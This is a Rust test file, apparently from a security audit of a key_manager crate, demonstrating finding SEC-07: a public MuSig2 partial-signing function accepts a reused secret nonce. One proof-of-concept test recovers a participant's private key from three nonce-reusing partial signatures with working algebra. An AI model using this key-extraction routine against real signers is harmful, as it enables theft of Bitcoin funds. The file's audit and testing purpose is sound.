//! SEC-07: `KeyManager::sign_partial_message` is a public signing oracle that
//! takes the `SecNonce` as a caller-supplied parameter and keeps no record of
//! which (nonce, message) pairs it has already signed.
//!
//! Secure behaviour: asking for a second partial signature that reuses a secret
//! nonce already consumed for a different message must be refused.
//!
//! `poc_sec_07_secnonce_reuse_is_refused` asserts exactly that.
//! `poc_sec_07_secnonce_reuse_recovers_private_key` goes further and recovers the
//! participant's private key from three such partial signatures.
//! Both FAIL (reproduce) on the current code.
//!
//! `poc_sec_07_stored_state_path_never_signs_new_inputs_under_one_nonce` bounds
//! the finding: it drives only the stored-state path that production callers
//! use (`get_my_partial_signature(s)`) and tries every lever a co-signer has.
//! Each attempt is refused or leaves the partial signature bit-for-bit
//! unchanged. Expected: PASSES.

use std::collections::HashMap;

use key_manager::bitcoin::hashes::{sha256, Hash, HashEngine};
use key_manager::bitcoin::PublicKey;
use key_manager::key_manager::KeyManager;
use key_manager::key_type::BitcoinKeyType;
use key_manager::musig2::musig::MuSig2SignerApi;
use key_manager::musig2::secp::{MaybeScalar, Point};
use key_manager::musig2::secp256k1::Scalar;

use crate::harness::{hex_of, key_manager_at, Scratch};

const SESSION: &str = "session_1";
const MSG_ID: &str = "msg_1";
const HONEST_MSG: &[u8] = b"honest sighash for the agreed transaction";

/// Drives a 2-of-2 MuSig2 session up to the point where partial signatures can
/// be produced, and returns (my km, my pubkey, aggregated pubkey).
fn session() -> (Scratch, KeyManager, PublicKey, PublicKey) {
    let scratch = Scratch::new("sec07");
    let me = key_manager_at(&scratch.db("me"));
    let peer = key_manager_at(&scratch.db("peer"));

    let my_pubkey = me.derive_keypair(BitcoinKeyType::P2tr, 0).unwrap();
    let peer_pubkey = peer.derive_keypair(BitcoinKeyType::P2tr, 0).unwrap();

    let participants = vec![my_pubkey, peer_pubkey];
    let agg = me
        .new_musig2_session(participants.clone(), my_pubkey)
        .unwrap();
    peer.new_musig2_session(participants, peer_pubkey).unwrap();

    me.generate_nonce(MSG_ID, HONEST_MSG.to_vec(), &agg, SESSION, None)
        .unwrap();
    peer.generate_nonce(MSG_ID, HONEST_MSG.to_vec(), &agg, SESSION, None)
        .unwrap();

    let my_nonces = me.get_my_pub_nonces(&agg, SESSION).unwrap();
    let peer_nonces = peer.get_my_pub_nonces(&agg, SESSION).unwrap();

    let mut map = HashMap::new();
    map.insert(peer_pubkey, peer_nonces);
    me.aggregate_nonces(&agg, SESSION, map).unwrap();

    let mut map = HashMap::new();
    map.insert(my_pubkey, my_nonces);
    peer.aggregate_nonces(&agg, SESSION, map).unwrap();

    // keep `peer` alive until the scratch dir is dropped
    std::mem::forget(peer);
    (scratch, me, my_pubkey, agg)
}

#[test]
fn poc_sec_07_secnonce_reuse_is_refused() {
    let (_scratch, me, my_pubkey, agg) = session();

    // The secret nonce is handed out by the key manager's own public API.
    let (message, secnonce, tweak, aggnonce) = me
        .musig2()
        .get_data_for_partial_signature(&agg, SESSION, MSG_ID)
        .unwrap();
    assert_eq!(message, HONEST_MSG.to_vec());

    let honest = me
        .sign_partial_message(
            &agg,
            my_pubkey,
            secnonce.clone(),
            aggnonce.clone(),
            tweak,
            message.clone(),
        )
        .expect("honest partial signature");

    // Same secret nonce, attacker-chosen message.
    let evil_msg = b"sighash that pays the attacker instead".to_vec();
    let evil = me.sign_partial_message(
        &agg,
        my_pubkey,
        secnonce.clone(),
        aggnonce.clone(),
        tweak,
        evil_msg.clone(),
    );

    if let Ok(sig) = &evil {
        eprintln!(
            "SEC-07: second partial signature produced under the SAME secnonce.\n\
             honest s = {}\n  evil s = {}",
            hex_of(&honest.serialize()),
            hex_of(&sig.serialize())
        );
        assert_ne!(
            honest, *sig,
            "two distinct partial signatures over one secret nonce"
        );
    }

    assert!(
        evil.is_err(),
        "SECURE BEHAVIOUR: a secret nonce already used for one message must not \
         be reusable for another; sign_partial_message accepted it"
    );
}

#[test]
fn poc_sec_07_secnonce_reuse_recovers_private_key() {
    let (_scratch, me, my_pubkey, agg) = session();

    let (message, secnonce, tweak, aggnonce) = me
        .musig2()
        .get_data_for_partial_signature(&agg, SESSION, MSG_ID)
        .unwrap();
    assert!(tweak.is_none(), "PoC assumes an untweaked session");

    // Three partial signatures, all under the SAME secret nonce.
    let messages: [Vec<u8>; 3] = [
        message.clone(),
        b"attacker message #2".to_vec(),
        b"attacker message #3".to_vec(),
    ];
    let mut s = Vec::new();
    for m in &messages {
        match me.sign_partial_message(
            &agg,
            my_pubkey,
            secnonce.clone(),
            aggnonce.clone(),
            tweak,
            m.clone(),
        ) {
            Ok(sig) => s.push(sig),
            Err(e) => {
                eprintln!("SEC-07: nonce reuse refused ({e}) - finding does not reproduce");
                return;
            }
        }
    }

    // ---- recover the private key from the three partial signatures ----
    let ctx = me.get_key_agg_context(&agg).unwrap();
    let q: Point = ctx.aggregated_pubkey();
    let my_point = Point::from(key_manager::musig2::helper::to_musig_pubkey(my_pubkey).unwrap());
    let a: MaybeScalar = ctx.key_coefficient(my_point).unwrap();

    // s_i = (k1 + b_i*k2).negate_if(parity(R_i)) + e_i*a*d
    //  =>  s_i.negate_if(parity(R_i)) = k1 + b_i*k2 + e_i.negate_if(parity(R_i))*a*d
    let mut bb = Vec::new();
    let mut ee = Vec::new();
    let mut ss = Vec::new();
    for (i, m) in messages.iter().enumerate() {
        let b: MaybeScalar = aggnonce.nonce_coefficient(q, m);
        let r: Point = aggnonce.final_nonce(b);
        let e = bip340_challenge(&r.serialize_xonly(), &q.serialize_xonly(), m);
        bb.push(b);
        ee.push(e.negate_if(r.parity()));
        ss.push(s[i].negate_if(r.parity()));
    }

    // Eliminate k1 by subtracting equation 0 from equations 1 and 2, then solve
    // the resulting 2x2 system for (k2, w) where w = a*d.
    let a1 = bb[1] - bb[0];
    let b1 = ee[1] - ee[0];
    let p1 = ss[1] - ss[0];
    let a2 = bb[2] - bb[0];
    let b2 = ee[2] - ee[0];
    let p2 = ss[2] - ss[0];

    let det = a1 * b2 - b1 * a2;
    assert!(!det.is_zero(), "degenerate system");
    let w = (a1 * p2 - p1 * a2) * invert(det); // w = a*d
    let d = w * invert(a);
    let recovered = d.negate_if(q.parity());

    let actual = me.export_secret(&my_pubkey).unwrap();
    let recovered_bytes = recovered.serialize();
    eprintln!(
        "SEC-07: recovered secret key = {}",
        hex_of(&recovered_bytes)
    );
    assert_eq!(
        recovered_bytes.to_vec(),
        actual.to_bytes(),
        "SECURE BEHAVIOUR: the private key must NOT be derivable from partial \
         signatures; it was recovered from three nonce-reusing partial signatures"
    );
    panic!(
        "SEC-07 CONFIRMED: MuSig2 participant private key recovered from three \
         partial signatures produced over one reused secret nonce"
    );
}

// ---------------------------------------------------------------- helpers ----

fn bip340_challenge(r_xonly: &[u8; 32], q_xonly: &[u8; 32], msg: &[u8]) -> MaybeScalar {
    let tag = sha256::Hash::hash(b"BIP0340/challenge");
    let mut eng = sha256::Hash::engine();
    eng.input(tag.as_byte_array());
    eng.input(tag.as_byte_array());
    eng.input(r_xonly);
    eng.input(q_xonly);
    eng.input(msg);
    let h = sha256::Hash::from_engine(eng);
    MaybeScalar::reduce_from(h.as_byte_array())
}

/// Modular inverse over the secp256k1 group order via Fermat (x^(n-2)).
/// `secp::Scalar::invert` needs the `k256`/`secp256k1-invert` feature, which is
/// not enabled in this dependency tree.
fn invert(x: MaybeScalar) -> MaybeScalar {
    // n - 2
    const EXP: [u8; 32] = [
        0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF,
        0xFE, 0xBA, 0xAE, 0xDC, 0xE6, 0xAF, 0x48, 0xA0, 0x3B, 0xBF, 0xD2, 0x5E, 0x8C, 0xD0, 0x36,
        0x41, 0x3F,
    ];
    let mut result = MaybeScalar::one();
    let mut base = x;
    for byte in EXP.iter().rev() {
        for bit in 0..8 {
            if (byte >> bit) & 1 == 1 {
                result = result * base;
            }
            base = base * base;
        }
    }
    result
}

// ------------------------------------------- stored-state path (bound) ----

const SAFE_MSG: &[u8] = b"agreed sighash";

#[test]
fn poc_sec_07_stored_state_path_never_signs_new_inputs_under_one_nonce() {
    let scratch = Scratch::new("sec07-stored");
    let me = key_manager_at(&scratch.db("me"));
    let peer = key_manager_at(&scratch.db("peer"));

    let my_pubkey = me.next_keypair(BitcoinKeyType::P2tr).unwrap();
    let peer_pubkey = peer.next_keypair(BitcoinKeyType::P2tr).unwrap();
    let participants = vec![my_pubkey, peer_pubkey];
    let agg = me
        .new_musig2_session(participants.clone(), my_pubkey)
        .unwrap();
    peer.new_musig2_session(participants, peer_pubkey).unwrap();

    me.generate_nonce(MSG_ID, SAFE_MSG.to_vec(), &agg, SESSION, None)
        .unwrap();
    peer.generate_nonce(MSG_ID, SAFE_MSG.to_vec(), &agg, SESSION, None)
        .unwrap();
    // A second, valid nonce the malicious co-signer would like to swap in.
    peer.generate_nonce("other", b"other sighash".to_vec(), &agg, SESSION, None)
        .unwrap();
    let peer_nonce = peer.get_my_pub_nonce(&agg, SESSION, MSG_ID).unwrap();
    let evil_nonce = peer.get_my_pub_nonce(&agg, SESSION, "other").unwrap();
    assert_ne!(peer_nonce, evil_nonce);

    let mut map = HashMap::new();
    map.insert(peer_pubkey, vec![(MSG_ID.to_string(), peer_nonce)]);
    me.aggregate_nonces(&agg, SESSION, map).unwrap();

    let baseline = me.get_my_partial_signature(&agg, SESSION, MSG_ID).unwrap();
    eprintln!(
        "SEC-07: baseline partial sig = {}",
        hex_of(&baseline.serialize())
    );

    // 1. Asking again (single and batch) re-signs identical inputs.
    assert_eq!(
        me.get_my_partial_signature(&agg, SESSION, MSG_ID).unwrap(),
        baseline
    );
    assert_eq!(
        me.get_my_partial_signatures(&agg, SESSION).unwrap(),
        vec![(MSG_ID.to_string(), baseline)]
    );

    // 2. The co-signer cannot replace its nonce once stored.
    let mut map = HashMap::new();
    map.insert(peer_pubkey, vec![(MSG_ID.to_string(), evil_nonce.clone())]);
    let replaced = me.aggregate_nonces(&agg, SESSION, map);
    eprintln!("SEC-07: replace peer nonce            -> {replaced:?}");
    assert!(replaced.is_err());

    // 3. The message bound to MSG_ID cannot be changed.
    let rebind = me.generate_nonce(MSG_ID, b"other msg".to_vec(), &agg, SESSION, None);
    eprintln!("SEC-07: rebind message to MSG_ID      -> {rebind:?}");
    assert!(rebind.is_err());

    // 4. A new tweak for the same message id is ignored (the stored tweak wins).
    let tweak = Scalar::from_be_bytes([7u8; 32]).unwrap();
    let retweak = me.generate_nonce(MSG_ID, SAFE_MSG.to_vec(), &agg, SESSION, Some(tweak));
    eprintln!("SEC-07: re-generate with a new tweak  -> {retweak:?} (no-op)");
    assert_eq!(
        me.get_my_partial_signature(&agg, SESSION, MSG_ID).unwrap(),
        baseline
    );

    // 5. Injecting a nonce under the peer's key in UNCOMPRESSED form (a distinct
    //    storage key that passes the `!= my_pub_key` check) or under a
    //    non-participant key (SEC-10) does not reach the aggregate nonce, which is
    //    summed over the stored participant list only.
    let alias = PublicKey {
        compressed: false,
        inner: peer_pubkey.inner,
    };
    let mut map = HashMap::new();
    map.insert(alias, vec![(MSG_ID.to_string(), evil_nonce.clone())]);
    let aliased = me.aggregate_nonces(&agg, SESSION, map);
    eprintln!("SEC-07: inject under uncompressed alias -> {aliased:?}");
    assert_eq!(
        me.get_my_partial_signature(&agg, SESSION, MSG_ID).unwrap(),
        baseline,
        "aggregate nonce changed under an aliased key"
    );

    eprintln!(
        "SEC-07: every co-signer lever was refused or left the signature unchanged; \
         the same in-process caller can call export_secret -> {}",
        me.export_secret(&my_pubkey).is_ok()
    );
}
